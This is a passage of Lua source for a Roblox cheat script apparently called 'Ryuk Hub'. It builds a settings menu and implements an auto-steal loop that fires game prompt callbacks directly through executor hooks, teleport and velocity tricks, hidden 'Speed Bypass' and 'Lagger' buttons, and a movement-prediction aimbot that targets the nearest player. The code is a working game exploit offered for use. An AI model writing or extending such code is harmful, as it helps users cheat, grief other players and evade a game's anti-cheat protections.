		if ultraVisual then ultraVisual(on) end
		if on then enableUltraMode() else disableUltraMode() end
	end
end
do
	local fontVisual
	fontVisual = mkToggle("Settings","Custom Font",nil,State.customFontEnabled,function(on)
		setCustomFont(on)
	end)
	setCustomFont = function(on)
		if fontVisual then fontVisual(on) end
		if on then
			enableCustomFont()
			if not State.customFontEnabled and fontVisual then fontVisual(false) end
		else
			disableCustomFont()
		end
	end
end
do
	local row=mkRow("Settings",ROW_H)
	mkLbl(row,"Sky Theme",8,0,0.55,ROW_H,10,C.white,Enum.Font.GothamBold)
	local btn=Instance.new("TextButton",row)
	btn.Size=UDim2.new(0,112,0,20); btn.Position=UDim2.new(1,-116,0.5,-10)
	btn.BackgroundColor3=C.ink; btn.BorderSizePixel=0; btn.Text=State.skyTheme
	btn.TextColor3=C.white; btn.Font=Enum.Font.GothamBlack; btn.TextSize=8
	Instance.new("UICorner",btn).CornerRadius=UDim.new(0,5)
	Instance.new("UIStroke",btn).Color=C.pink
	State.skyThemeBtn=btn
	btn.Activated:Connect(function()
		local idx=1
		for i,name in ipairs(RyukSkyOrder) do
			if name==State.skyTheme then idx=i; break end
		end
		idx=idx % #RyukSkyOrder + 1
		local theme=RyukSkyOrder[idx]
		btn.Text=theme
		applySkyTheme(theme)
	end)
end
gap("Mechanics",4); div("Mechanics"); gap("Mechanics",4)

sect("Mechanics","Steal Settings")
stealDurationBox=mkInput("Mechanics","Steal Duration (s)",Steal.StealDuration,function(v)
	local n=tonumber(v)
	if n and n>=0.1 and n<=10 then Steal.StealDuration=n; task.defer(function() if saveConfig then pcall(saveConfig,true) end end)
	else stealDurationBox.Text=tostring(Steal.StealDuration) end
end)
delayRadiusBox=mkInput("Mechanics","Delay Radius",Steal.DelayRadius,function(v)
	local n=tonumber(v)
	if n and n>=1 and n<=40 then
		Steal.DelayRadius=n; task.defer(function() if saveConfig then pcall(saveConfig,true) end end)
	else delayRadiusBox.Text=tostring(Steal.DelayRadius) end
end)
stopTimeBox=mkInput("Mechanics","Stop Time (s)",Steal.StopTime,function(v)
	local n=tonumber(v)
	if n and n>=0.05 and n<=1.29 then
		Steal.StopTime=n; task.defer(function() if saveConfig then pcall(saveConfig,true) end end)
	else stopTimeBox.Text=tostring(Steal.StopTime) end
end)
setStopTime=mkToggle("Mechanics","Stop Time",nil,Steal.StopEnabled,function(on)
	if Steal.mode == "Semi" then
		on = false
		Steal.StopEnabled = false
		setStopTime(false)
		if stopTimeBox then stopTimeBox.Text = tostring(Steal.StopTime) end
		return
	end
	Steal.StopEnabled=on
	task.defer(function() if saveConfig then pcall(saveConfig,true) end end)
end)

gap("Mechanics",4); div("Mechanics"); gap("Mechanics",4)
sect("Mechanics","Grab Radius")

local radRow=mkRow("Mechanics",ROW_H)
mkLbl(radRow,"Grab Radius",8,0,0.55,ROW_H,10,C.white,Enum.Font.GothamBold)
UI.radValBtn=Instance.new("TextButton",radRow)
UI.radValBtn.Size=UDim2.new(0,70,0,20); UI.radValBtn.Position=UDim2.new(1,-74,0.5,-10)
UI.radValBtn.BackgroundColor3=C.ink; UI.radValBtn.BorderSizePixel=0; UI.radValBtn.Text=tostring(Steal.StealRadius)
UI.radValBtn.TextColor3=C.white; UI.radValBtn.Font=Enum.Font.GothamBlack; UI.radValBtn.TextSize=11
Instance.new("UICorner",UI.radValBtn).CornerRadius=UDim.new(0,5); Instance.new("UIStroke",UI.radValBtn).Color=C.pink
local typing2=false
UI.radValBtn.Activated:Connect(function()
	if typing2 then return end; typing2=true
	local tb=Instance.new("TextBox",radRow)
	tb.Size=UI.radValBtn.Size; tb.Position=UI.radValBtn.Position
	tb.BackgroundColor3=C.row; tb.BorderSizePixel=0; tb.Text=tostring(Steal.StealRadius)
	tb.TextColor3=C.white; tb.Font=Enum.Font.GothamBlack; tb.TextSize=11; tb.ClearTextOnFocus=false
	Instance.new("UICorner",tb).CornerRadius=UDim.new(0,5); Instance.new("UIStroke",tb).Color=C.pink; tb:CaptureFocus()
	tb.FocusLost:Connect(function()
		local n=tonumber(tb.Text)
		if n and n>=1 and n<=500 then
			Steal.StealRadius=math.floor(n); UI.radValBtn.Text=tostring(Steal.StealRadius)
			task.defer(function() if saveConfig then pcall(saveConfig,true) end end)
		end
		tb:Destroy(); typing2=false
	end)
end)

gap("Settings",4); div("Settings"); gap("Settings",4)

UI.saveBtn = mkBtn("Settings","Save Config",function() saveConfig() end)
gap("Settings",4)
local openLaggerBtn = mkBtn("_Hidden", "Open Lagger UI", function()
    if not laggerGuiRef or not laggerGuiRef.Parent then
        createLaggerUI()
    else
        laggerGuiRef.Enabled = true
        laggerGuiRef.Visible = true
    end
end)
gap("_Hidden",4)
local speedBypassBtn = mkBtn("_Hidden", "Speed Bypass", function()
    toggleSpeedBypassUI()
end)
gap("_Hidden",4)
-- ============================================================
-- SKIN CHANGER BUTTON
-- ============================================================
local skinChangerBtn = mkBtn("Settings", "Skin Changer", function()
    toggleSkinChangerUI()
end)
gap("Settings",4)
local musicPlayerBtn = mkBtn("Settings", "Music Player", function()
    State.musicUI.toggle()
end)
gap("Settings",4)

footer=Instance.new("TextLabel",pages["Settings"])
footer.Size=UDim2.new(1,0,0,14); footer.BackgroundTransparency=1; footer.LayoutOrder=nextLO("Settings")
footer.Text=""
footer.TextColor3=C.dim; footer.Font=Enum.Font.Gotham; footer.TextSize=8; footer.TextXAlignment=Enum.TextXAlignment.Center

-- ============================================================
-- AUTO STEAL BAR
-- ============================================================
local function createStealBar(char)
    if not State.instanceToken.alive then return end
    local head = char and char:FindFirstChild("Head")
    local oldBillboard = head and head:FindFirstChild("RyukStealBar")
    if oldBillboard then oldBillboard:Destroy() end
    local oldFixed = gui:FindFirstChild("RyukStealBar")
    if oldFixed then oldFixed:Destroy() end
    local oldScreen = gui.Parent and gui.Parent:FindFirstChild("RyukStealBar")
    if oldScreen and oldScreen:IsA("ScreenGui") then oldScreen:Destroy() end

    if State.stealBarDragConns then
        for _, connection in pairs(State.stealBarDragConns) do pcall(function() connection:Disconnect() end) end
    end
    State.stealBarDragConns = {}
    if Conns.stealBarStats then
        pcall(function() Conns.stealBarStats:Disconnect() end)
        Conns.stealBarStats = nil
    end
    if State.stealBarProgressTween then
        pcall(function() State.stealBarProgressTween:Cancel() end)
        State.stealBarProgressTween = nil
    end
    State.stealBarStatusDot = nil

    pbFrame = Instance.new("Frame", gui)
    pbFrame.Name = "RyukStealBar"
    pbFrame.Size = UDim2.new(0, 280, 0, 60)
    pbFrame.Position = State.stealBarPosition or UDim2.new(0.5, -140, 0, 35)
    pbFrame.BackgroundTransparency = 1
    pbFrame.BorderSizePixel = 0
    pbFrame.Active = true
    pbFrame.ZIndex = 80

    local bg = Instance.new("Frame", pbFrame)
    bg.Size = UDim2.new(1, 0, 1, 0)
    bg.BackgroundColor3 = Color3.fromRGB(10, 10, 20)
    bg.BackgroundTransparency = 0.15
    bg.BorderSizePixel = 0
    bg.ZIndex = 80
    Instance.new("UICorner", bg).CornerRadius = UDim.new(0, 12)

    local border = Instance.new("Frame", pbFrame)
    border.Size = UDim2.new(1, 0, 1, 0)
    border.BackgroundTransparency = 1
    border.BorderSizePixel = 2
    border.BorderColor3 = Color3.fromRGB(128, 0, 255)
    border.ZIndex = 81
    Instance.new("UICorner", border).CornerRadius = UDim.new(0, 12)

    local bannerFrame = Instance.new("Frame", pbFrame)
    bannerFrame.Size = UDim2.new(1, 0, 0, 22)
    bannerFrame.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
    bannerFrame.BackgroundTransparency = 0.3
    bannerFrame.BorderSizePixel = 0
    bannerFrame.ZIndex = 81
    Instance.new("UICorner", bannerFrame).CornerRadius = UDim.new(0, 12)

    local icon = Instance.new("ImageLabel", bannerFrame)
    icon.Size = UDim2.new(0, 16, 0, 16)
    icon.Position = UDim2.new(0, 6, 0.5, -8)
    icon.BackgroundTransparency = 1
    icon.BorderSizePixel = 0
    icon.Image = "rbxassetid://113017732219509"
    icon.ScaleType = Enum.ScaleType.Crop
    icon.ZIndex = 82
    Instance.new("UICorner", icon).CornerRadius = UDim.new(0, 4)

    UI.progressRadLbl = Instance.new("TextLabel", bannerFrame)
    UI.progressRadLbl.Size = UDim2.new(1, -88, 1, 0)
    UI.progressRadLbl.Position = UDim2.new(0, 26, 0, 0)
    UI.progressRadLbl.BackgroundTransparency = 1
    UI.progressRadLbl.Text = "RYUK HUB  •  Ping: 0ms  •  FPS: 0"
    UI.progressRadLbl.TextColor3 = Color3.fromRGB(220, 220, 255)
    UI.progressRadLbl.Font = Enum.Font.GothamBold
    UI.progressRadLbl.TextSize = 11
    UI.progressRadLbl.TextXAlignment = Enum.TextXAlignment.Left
    UI.progressRadLbl.TextYAlignment = Enum.TextYAlignment.Center
    UI.progressRadLbl.ZIndex = 82

    local statsFrames, statsElapsed = 0, 0
    Conns.stealBarStats = RunService.RenderStepped:Connect(function(dt)
        if not UI.progressRadLbl or not UI.progressRadLbl.Parent then return end
        statsFrames = statsFrames + 1
        statsElapsed = statsElapsed + dt
        if statsElapsed < 0.5 then return end

        local ping = 0
        pcall(function()
            local network = game:GetService("Stats"):FindFirstChild("Network")
            local server = network and network:FindFirstChild("ServerStatsItem")
            local dataPing = server and server:FindFirstChild("Data Ping")
            if dataPing then
                local value = dataPing:GetValue()
                if type(value) == "number" then ping = math.floor(value + 0.5) end
            end
        end)
        local fps = math.floor(statsFrames / math.max(statsElapsed, 0.001) + 0.5)
        UI.progressRadLbl.Text = "RYUK HUB  •  Ping: " .. ping .. "ms  •  FPS: " .. fps
        statsFrames, statsElapsed = 0, 0
    end)

    local statusDot = Instance.new("Frame", bannerFrame)
    statusDot.Size = UDim2.new(0, 6, 0, 6)
    statusDot.Position = UDim2.new(1, -56, 0.5, -3)
    statusDot.BackgroundColor3 = Color3.fromRGB(0, 255, 100)
    statusDot.BorderSizePixel = 0
    statusDot.ZIndex = 82
    Instance.new("UICorner", statusDot).CornerRadius = UDim.new(1, 0)
    State.stealBarStatusDot = statusDot

    local pbg = Instance.new("Frame", pbFrame)
    pbg.Size = UDim2.new(0.94, 0, 0, 18)
    pbg.Position = UDim2.new(0.03, 0, 0, 34)
    pbg.BackgroundColor3 = Color3.fromRGB(30, 30, 45)
    pbg.BackgroundTransparency = 0.5
    pbg.BorderSizePixel = 0
    Instance.new("UICorner", pbg).CornerRadius = UDim.new(0, 9)
    pbg.ZIndex = 81

    UI.progressFill = Instance.new("Frame", pbg)
    UI.progressFill.Size = UDim2.new(0, 0, 1, 0)
    UI.progressFill.BackgroundColor3 = Color3.fromRGB(165, 165, 165)
    UI.progressFill.BackgroundTransparency = 0
    UI.progressFill.BorderSizePixel = 0
    Instance.new("UICorner", UI.progressFill).CornerRadius = UDim.new(0, 9)
    UI.progressFill.ZIndex = 82

    UI.progressPct = Instance.new("TextLabel", bannerFrame)
    UI.progressPct.Size = UDim2.new(0, 42, 1, 0)
    UI.progressPct.Position = UDim2.new(1, -46, 0, 0)
    UI.progressPct.BackgroundTransparency = 1
    UI.progressPct.Text = "0%"
    UI.progressPct.TextColor3 = Color3.fromRGB(225, 225, 225)
    UI.progressPct.Font = Enum.Font.GothamBold
    UI.progressPct.TextSize = 10
    UI.progressPct.TextXAlignment = Enum.TextXAlignment.Center
    UI.progressPct.TextYAlignment = Enum.TextYAlignment.Center
    UI.progressPct.ZIndex = 83

    local dragging, dragStart, startPosition = false, nil, nil
    State.stealBarDragConns.began = pbFrame.InputBegan:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
            dragging = true
            dragStart = input.Position
            startPosition = pbFrame.Position
        end
    end)
    State.stealBarDragConns.changed = UIS.InputChanged:Connect(function(input)
        if dragging and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
            local delta = input.Position - dragStart
            pbFrame.Position = UDim2.new(startPosition.X.Scale, startPosition.X.Offset + delta.X, startPosition.Y.Scale, startPosition.Y.Offset + delta.Y)
        end
    end)
    State.stealBarDragConns.ended = UIS.InputEnded:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
            dragging = false
            if pbFrame and pbFrame.Parent then State.stealBarPosition = pbFrame.Position end
        end
    end)
end

State.updateStealProgress = function(progress)
    progress = math.clamp(tonumber(progress) or 0, 0, 1)
    if State.stealBarProgressTween then
        pcall(function() State.stealBarProgressTween:Cancel() end)
        State.stealBarProgressTween = nil
    end
    if UI.progressFill and UI.progressFill.Parent then
        UI.progressFill.Size = UDim2.new(progress, 0, 1, 0)
        UI.progressFill.BackgroundColor3 = Color3.fromRGB(165, 165, 165)
    end
    if UI.progressPct and UI.progressPct.Parent then
        UI.progressPct.Text = math.floor(progress * 100) .. "%"
    end
    if State.stealBarStatusDot and State.stealBarStatusDot.Parent then
        State.stealBarStatusDot.BackgroundColor3 = (progress > 0 and progress < 1)
            and Color3.fromRGB(255, 200, 50)
            or Color3.fromRGB(0, 255, 100)
    end
end

local function resetStealProgress(animated)
    if State.stealBarProgressTween then
        pcall(function() State.stealBarProgressTween:Cancel() end)
        State.stealBarProgressTween = nil
    end
    if UI.progressFill and UI.progressFill.Parent then
        UI.progressFill.BackgroundColor3 = Color3.fromRGB(165, 165, 165)
        if animated then
            State.stealBarProgressTween = TweenService:Create(
                UI.progressFill,
                TweenInfo.new(0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),
                {Size = UDim2.new(0, 0, 1, 0)}
            )
            State.stealBarProgressTween:Play()
        else
            UI.progressFill.Size = UDim2.new(0, 0, 1, 0)
        end
    end
    if UI.progressPct and UI.progressPct.Parent then UI.progressPct.Text = "0%" end
    if State.stealBarStatusDot and State.stealBarStatusDot.Parent then
        State.stealBarStatusDot.BackgroundColor3 = Color3.fromRGB(0, 255, 100)
    end
end

local function isMyPlotByName(plotName)
    local plots = workspace:FindFirstChild("Plots")
    if not plots then return false end
    local plot = plots:FindFirstChild(plotName)
    if not plot then return false end
    local sign = plot:FindFirstChild("PlotSign")
    if sign then
        local yb = sign:FindFirstChild("YourBase")
        if yb and yb:IsA("BillboardGui") then
            return yb.Enabled == true
        end
    end
    return false
end

-- ============================================================
-- AUTO STEAL (old version)
-- ============================================================
local function findNearestPrompt()
    local char = LP.Character
    if not char then return nil, nil, nil end
    local root = char:FindFirstChild("HumanoidRootPart")
    if not root then return nil, nil, nil end
    
    local plots = workspace:FindFirstChild("Plots")
    if not plots then return nil, nil, nil end
    
    local nearestPrompt, nearestDist, nearestName = nil, math.huge, nil
    
    for _, plot in ipairs(plots:GetChildren()) do
        if isMyPlotByName(plot.Name) then continue end

        local pods = plot:FindFirstChild("AnimalPodiums")
        if not pods then continue end
        
        for _, pod in ipairs(pods:GetChildren()) do
            pcall(function()
                local base = pod:FindFirstChild("Base")
                local spawn = base and base:FindFirstChild("Spawn")
                if spawn then
                    local dist = (spawn.Position - root.Position).Magnitude
                    if dist < nearestDist and dist <= Steal.StealRadius then
                        local attachment = spawn:FindFirstChild("PromptAttachment")
                        if attachment then
                            for _, child in ipairs(attachment:GetChildren()) do
                                if child:IsA("ProximityPrompt") and child.ActionText and child.ActionText:find("Steal") then
                                    nearestPrompt, nearestDist, nearestName = child, dist, pod.Name
                                    break
                                end
                            end
                        end
                    end
                end
            end)
        end
    end
    
    return nearestPrompt, nearestDist, nearestName
end

local function executeSemiSteal(prompt, podName)
    if State.isStealing or not prompt then return end
    if not Steal.Data[prompt] then
        Steal.Data[prompt] = {hold = {}, trigger = {}, ready = true}
        pcall(function()
            if getconnections then
                for _, connection in ipairs(getconnections(prompt.PromptButtonHoldBegan)) do
                    if connection.Function then table.insert(Steal.Data[prompt].hold, connection.Function) end
                end
                for _, connection in ipairs(getconnections(prompt.Triggered)) do
                    if connection.Function then table.insert(Steal.Data[prompt].trigger, connection.Function) end
                end
            end
        end)
    end

    local data = Steal.Data[prompt]
    if not data.ready then return end
    data.ready = false
    State.isStealing = true
    Steal.currentPrompt = prompt

    State.updateStealProgress(0)

    task.spawn(function()
        local startTime = tick()
        local duration = Steal.StealDuration
        local semiRadius = Steal.semiRadius or 9
        local holdMin = Steal.semiHoldMin or 1.3
        local holdMax = Steal.semiHoldMax or 2.6
        local entryDelay = Steal.semiEntryDelay or 0.3

        for _, callback in ipairs(data.hold) do task.spawn(callback) end

        while State.isStealing and Steal.AutoStealEnabled and tick() - startTime < holdMin do
            local elapsed = tick() - startTime
            local progress = math.clamp(elapsed / holdMax, 0, 1)
            State.updateStealProgress(progress)
            task.wait()
        end

        if not State.isStealing or not Steal.AutoStealEnabled or not prompt.Parent then
            resetStealProgress(true)
            data.ready = true
            Steal.currentPrompt = nil
            State.isStealing = false
            return
        end

        local enteredRange = false
        local rangeStartTime = nil

        while State.isStealing and Steal.AutoStealEnabled and tick() - startTime < holdMax do
            local char = LP.Character
            local root = char and char:FindFirstChild("HumanoidRootPart")
            if not prompt.Parent or not prompt.Parent.Parent then
                break
            end

            if root then
                local pos = prompt.Parent.Parent.Position
                local dist = (root.Position - pos).Magnitude
                local elapsed = tick() - startTime
                local progress = math.clamp(elapsed / holdMax, 0, 1)
                State.updateStealProgress(progress)

                if dist <= semiRadius then
                    if not enteredRange then
                        enteredRange = true
                        rangeStartTime = tick()
                    end
                    if tick() - rangeStartTime >= entryDelay then
                        for _, callback in ipairs(data.trigger) do task.spawn(callback) end
                        State.updateStealProgress(1)
                        task.wait(0.1)
                        resetStealProgress(true)
                        data.ready = true
                        Steal.currentPrompt = nil
                        State.isStealing = false
                        return
                    end
                else
                    enteredRange = false
                    rangeStartTime = nil
                end
            end
            task.wait()
        end

        resetStealProgress(true)
        data.ready = true
        Steal.currentPrompt = nil
        State.isStealing = false
    end)
end

local function executeSteal(prompt, podName)
    if State.isStealing or not prompt then return end
    if not Steal.Data[prompt] then
        Steal.Data[prompt] = {hold = {}, trigger = {}, ready = true}
        pcall(function()
            if getconnections then
                for _, connection in ipairs(getconnections(prompt.PromptButtonHoldBegan)) do
                    if connection.Function then table.insert(Steal.Data[prompt].hold, connection.Function) end
                end
                for _, connection in ipairs(getconnections(prompt.Triggered)) do
                    if connection.Function then table.insert(Steal.Data[prompt].trigger, connection.Function) end
                end
            end
        end)
    end

    local data = Steal.Data[prompt]
    if not data.ready then return end
    data.ready = false
    State.isStealing = true
    Steal.currentPrompt = prompt

    State.updateStealProgress(0)

    task.spawn(function()
        for _, callback in ipairs(data.hold) do task.spawn(callback) end
        local startTime = tick()
        local duration = Steal.StealDuration
        State.stealStartTime = startTime

        if Steal.StopEnabled then
            while State.isStealing and Steal.AutoStealEnabled do
                local elapsed = tick() - startTime
                if elapsed >= Steal.StopTime then break end
                local progress = math.clamp(elapsed / duration, 0, 1)
                State.updateStealProgress(progress)

                local char = LP.Character
                local root = char and char:FindFirstChild("HumanoidRootPart")
                if not prompt.Parent or not prompt.Parent.Parent then break end
                if root and (root.Position - prompt.Parent.Parent.Position).Magnitude > Steal.StealRadius then break end
                task.wait()
            end

            if not State.isStealing or not Steal.AutoStealEnabled then
                resetStealProgress(true)
                data.ready = true
                Steal.currentPrompt = nil
                return
            end

            local stopProgress = math.clamp(Steal.StopTime / duration, 0, 1)
            State.updateStealProgress(stopProgress)

            local phase2Timeout = math.max(2.99 - Steal.StopTime - math.max(duration - Steal.StopTime, 0), 0.05)
            local phase2Start = tick()

            while State.isStealing and Steal.AutoStealEnabled do
                if tick() - phase2Start >= phase2Timeout then
                    resetStealProgress()
                    data.ready = true
                    State.isStealing = false
                    Steal.currentPrompt = nil
                    task.wait()
                    executeSteal(prompt, podName)
                    return
                end

                local char = LP.Character
                local root = char and char:FindFirstChild("HumanoidRootPart")
                if not prompt.Parent or not prompt.Parent.Parent then
                    State.isStealing = false
                    Steal.currentPrompt = nil
                    resetStealProgress()
                    data.ready = true
                    return
                end

                if root then
                    local distance = (root.Position - prompt.Parent.Parent.Position).Magnitude
                    if distance <= Steal.DelayRadius then
                        break
                    elseif distance > Steal.StealRadius then
                        State.isStealing = false
                        Steal.currentPrompt = nil
                        resetStealProgress()
                        data.ready = true
                        return
                    end
                end
                task.wait()
            end

            if State.isStealing and Steal.AutoStealEnabled then
                local fillStart = tick()
                local fillDuration = math.max(duration - Steal.StopTime, 0.05)
                while State.isStealing and Steal.AutoStealEnabled do
                    local fillProgress = math.clamp((tick() - fillStart) / fillDuration, 0, 1)
                    local progress = stopProgress + fillProgress * (1 - stopProgress)
                    State.updateStealProgress(progress)
                    if fillProgress >= 1 then break end
                    task.wait()
                end
                if State.isStealing and Steal.AutoStealEnabled then
                    for _, callback in ipairs(data.trigger) do task.spawn(callback) end
                end
            end
        else
            while State.isStealing and Steal.AutoStealEnabled do
                local elapsed = tick() - startTime
                local progress = math.clamp(elapsed / duration, 0, 1)
                State.updateStealProgress(progress)

                local char = LP.Character
                local root = char and char:FindFirstChild("HumanoidRootPart")
                if not prompt.Parent or not prompt.Parent.Parent then break end
                if root and (root.Position - prompt.Parent.Parent.Position).Magnitude > Steal.StealRadius then break end
                if elapsed >= duration then
                    for _, callback in ipairs(data.trigger) do task.spawn(callback) end
                    break
                end
                task.wait()
            end
        end

        Steal.stealCounter = Steal.stealCounter + 1
        resetStealProgress(true)
        data.ready = true
        State.isStealing = false
        Steal.currentPrompt = nil
    end)
end

local stealLoopThread = nil

startAutoSteal = function()
    if stealLoopThread then return end
    Steal.autoLoopActive = true
    Steal.AutoStealEnabled = true
    stealLoopThread = RunService.Heartbeat:Connect(function()
        if not Steal.AutoStealEnabled or State.isStealing then return end
        local prompt, _, podName = findNearestPrompt()
        if prompt then
            if Steal.mode == "Semi" then
                executeSemiSteal(prompt, podName)
            else
                executeSteal(prompt, podName)
            end
        end
    end)
    Conns.autoSteal = stealLoopThread
    print("✅ Auto Steal STARTED (Mode: " .. Steal.mode .. ")")
end

stopAutoSteal = function()
    Steal.autoLoopActive = false
    Steal.AutoStealEnabled = false
    if stealLoopThread then
        pcall(function() stealLoopThread:Disconnect() end)
        stealLoopThread = nil 
    end
    Conns.autoSteal = nil
    State.isStealing = false
    Steal.currentPrompt = nil
    resetStealProgress(true)
    print("⏹️ Auto Steal STOPPED")
end

local function setupCharacter(char)
    task.wait(0.5)
    if not State.instanceToken.alive then return end
    local loaded, failure = pcall(createStealBar, char)
    if not loaded then warn("Auto Steal bar failed to load: " .. tostring(failure)) end
end

State.trackConnection(LP.CharacterAdded:Connect(function(char)
    task.spawn(setupCharacter, char)
end))

if LP.Character then
    task.spawn(setupCharacter, LP.Character)
end

if not pbFrame or not pbFrame.Parent then createStealBar(LP.Character) end

local DROP_ASCEND_DURATION=0.2
local DROP_ASCEND_SPEED=150
local _dropConn=nil
runDropBrainrot=function()
	if State.dropEnabled then return end
	local char=LP.Character; if not char then return end
	local root=char:FindFirstChild("HumanoidRootPart"); if not root then return end
	State.dropEnabled=true
	local t0=tick()
	if _dropConn then _dropConn:Disconnect(); _dropConn=nil end
	_dropConn=RunService.Heartbeat:Connect(function()
		local r=char and char:FindFirstChild("HumanoidRootPart")
		if not r then
			if _dropConn then _dropConn:Disconnect(); _dropConn=nil end
			State.dropEnabled=false
			return
		end
		if tick()-t0>=DROP_ASCEND_DURATION then
			if _dropConn then _dropConn:Disconnect(); _dropConn=nil end
			local rp=RaycastParams.new()
			rp.FilterDescendantsInstances={char}
			rp.FilterType=Enum.RaycastFilterType.Exclude
			local rr=workspace:Raycast(r.Position,Vector3.new(0,-2000,0),rp)
			if rr then
				local hum2=char:FindFirstChildOfClass("Humanoid")
				local off=(hum2 and hum2.HipHeight or 2)+(r.Size.Y/2)
				r.CFrame=CFrame.new(r.Position.X,rr.Position.Y+off,r.Position.Z)
				r.Velocity=Vector3.new(0,0,0)
			end
			State.dropEnabled=false
			return
		end
		r.Velocity=Vector3.new(r.Velocity.X,DROP_ASCEND_SPEED,r.Velocity.Z)
	end)
end
stopDropBrainrot=function()
	State.dropEnabled=false
	if _dropConn then _dropConn:Disconnect(); _dropConn=nil end
end

doTpDown=function()
	pcall(function()
		local c=LP.Character; if not c then return end
		local r=c:FindFirstChild("HumanoidRootPart"); if not r then return end
		r.CFrame=CFrame.new(r.Position.X,-7.00,r.Position.Z)
			*CFrame.Angles(0,select(2,r.CFrame:ToEulerAnglesYXZ()),0)
		r.AssemblyLinearVelocity=Vector3.zero
	end)
end

doInstaReset = function()
	pcall(function()
		local c = LP.Character
		if not c then return end
		local r = c:FindFirstChild("HumanoidRootPart")
		if not r then return end
		r.AssemblyLinearVelocity = Vector3.new(
			r.AssemblyLinearVelocity.X,
			10000000,
			r.AssemblyLinearVelocity.Z
		)
	end)
end

local function doAutoTPDown(force)
	local c=LP.Character; if not c then return end
	local r=c:FindFirstChild("HumanoidRootPart"); if not r then return end
	local hum2=c:FindFirstChildOfClass("Humanoid"); if not hum2 then return end
	if not force then
		if hum2.FloorMaterial~=Enum.Material.Air then return end
		if r.Position.Y<State.autoTPHeight then return end
	end
	r.CFrame=CFrame.new(r.Position.X,-7.00,r.Position.Z)
		*CFrame.Angles(0,select(2,r.CFrame:ToEulerAnglesYXZ()),0)
	r.AssemblyLinearVelocity=Vector3.zero
end

startAutoTP=function()
	if autoTPThread then task.cancel(autoTPThread); autoTPThread=nil end
	State.autoTPEnabled=true
	autoTPThread=task.spawn(function()
		while State.autoTPEnabled do
			task.wait(0.1)
			pcall(function() doAutoTPDown(false) end)
		end
	end)
end

stopAutoTP=function()
	State.autoTPEnabled=false
	if autoTPThread then task.cancel(autoTPThread); autoTPThread=nil end
end

local function findBat()
	local char = LP.Character; if not char then return nil end
	for _, tool in ipairs(char:GetChildren()) do
		if tool:IsA("Tool") and (tool.Name:lower():find("bat") or tool.Name:lower():find("slap")) then return tool end
	end
	local bp = LP:FindFirstChild("Backpack")
	if bp then
		for _, tool in ipairs(bp:GetChildren()) do
			if tool:IsA("Tool") and (tool.Name:lower():find("bat") or tool.Name:lower():find("slap")) then return tool end
		end
	end
	return nil
end

-- ============================================================
-- CIRCLE COMBAT ENGINE (replaces old simple aimbot)
-- ============================================================
do
	local CIRCLE = {
		predictionSphere = nil,
		targetPlayer = nil,
		lastTargetPos = nil,
		targetVelocity = Vector3.new(0,0,0),
		smoothedVelocity = Vector3.new(0,0,0),
		velocityHistory = {},
		MAX_HISTORY = 8,
		airborneTime = 0,
		lastActivationTime = 0,
		highYVelocityTime = 0,
		pingHistory = {},
		currentPing = 0.1,
		accelerationHistory = {},
		MAX_ACCEL_HISTORY = 4,
		lastDirectionChangeTime = 0,
		previousDirection = nil,
		wasAirborne = false,
		aerialVelocityHistory = {},
		MAX_AERIAL_HISTORY = 6,
		aerialSmoothVelocity = Vector3.new(0,0,0),
		lastYVelocity = 0,
		peakHeight = 0,
		groundHeight = 0,
		lastJumpTime = 0,
		isMultiJumping = false,
		verticalVelocityHistory = {},
		MAX_VERTICAL_HISTORY = 5,
		lastGroundedPosition = nil,
		realPingMs = 0,
	}

	local CIRCCONFIG = {
		FOLLOW_SPEED = State.autoBatSpeed or 55,
		ACTIVATE_DISTANCE = 13,
		MIN_FOLLOW_DISTANCE = 1,
		PREDICTION_TIME = 0.22,
		PREDICT_AHEAD = 3,
		JUMP_SPEED_BOOST = 1.5,
		JUMP_THRESHOLD = 8,
		MAX_SPEED = State.autoBatSpeed or 59,
		ACTIVATION_DELAY = 0.2,
		AIRBORNE_THRESHOLD = 0.15,
		FLOAT_Y_THRESHOLD = 3,
		FALLING_THRESHOLD = -8,
		RISING_THRESHOLD = 8,
		VERTICAL_OFFSET_MULTIPLIER = 0.15,
		JUMPBOOST_Y_THRESHOLD = 35,
		EXTREME_JUMPBOOST_THRESHOLD = 50,
		JUMPBOOST_SUSTAINED_TIME = 0.15,
		MAX_VELOCITY_CHANGE = 150,
		VELOCITY_SMOOTHING = 0.2,
		MAX_HORIZONTAL_VELOCITY = 80,
		ERRATIC_MOVEMENT_THRESHOLD = 3,
		SERVER_TICKRATE = 1/60,
		PING_SAMPLE_SIZE = 10,
		MIN_PING_COMPENSATION = 0.03,
		MAX_PING_COMPENSATION = 0.25,
		ACCELERATION_PREDICTION_WEIGHT = 0.3,
		DIRECTION_CHANGE_DETECTION_TIME = 0.12,
		QUICK_DIRECTION_CHANGE_MULTIPLIER = 1.5,
		GRAVITY = 196.2,
		AIR_CONTROL_FACTOR = 0.8,
		AERIAL_VELOCITY_DECAY = 0.95,
		AERIAL_DIRECTION_CHANGE_WEIGHT = 0.6,
		MIN_AIRBORNE_TIME = 0.08,
		AERIAL_SMOOTHING = 0.15,
		PEAK_JUMP_THRESHOLD = 3,
		AERIAL_PREDICTION_BOOST = 1.2,
		STRAFE_DETECTION_THRESHOLD = 0.7,
		HIGH_JUMP_THRESHOLD = 20,
		FALLING_SPEED_THRESHOLD = -15,
		GRAVITY_PREDICTION_WEIGHT = 1.0,
		MULTI_JUMP_DETECTION_WINDOW = 0.2,
		UPWARD_VELOCITY_RESET_THRESHOLD = 10,
		VERTICAL_POSITION_LEAD = 2.5,
		FALLING_VERTICAL_LEAD = 3.5,
		SPHERE_SMOOTH_SPEED = 15,
	}

	local CircleState = CIRCLE
	local CircleCFG = CIRCCONFIG

	local function getNearestPlayer()
		local char=LP.Character; if not char then return nil end
		local root=char:FindFirstChild("HumanoidRootPart"); if not root then return nil end
		local myPos=root.Position; local nearestDist=math.huge; local nearestPlayer=nil
		for _,p in ipairs(Players:GetPlayers()) do
			if p~=LP and p.Character then
				local otherRoot=p.Character:FindFirstChild("HumanoidRootPart")
				if otherRoot then local dist=(myPos-otherRoot.Position).Magnitude; if dist<nearestDist then nearestDist=dist; nearestPlayer=p end end
			end
		end
		return nearestPlayer
	end

	local function getCircleCombatTool(char)
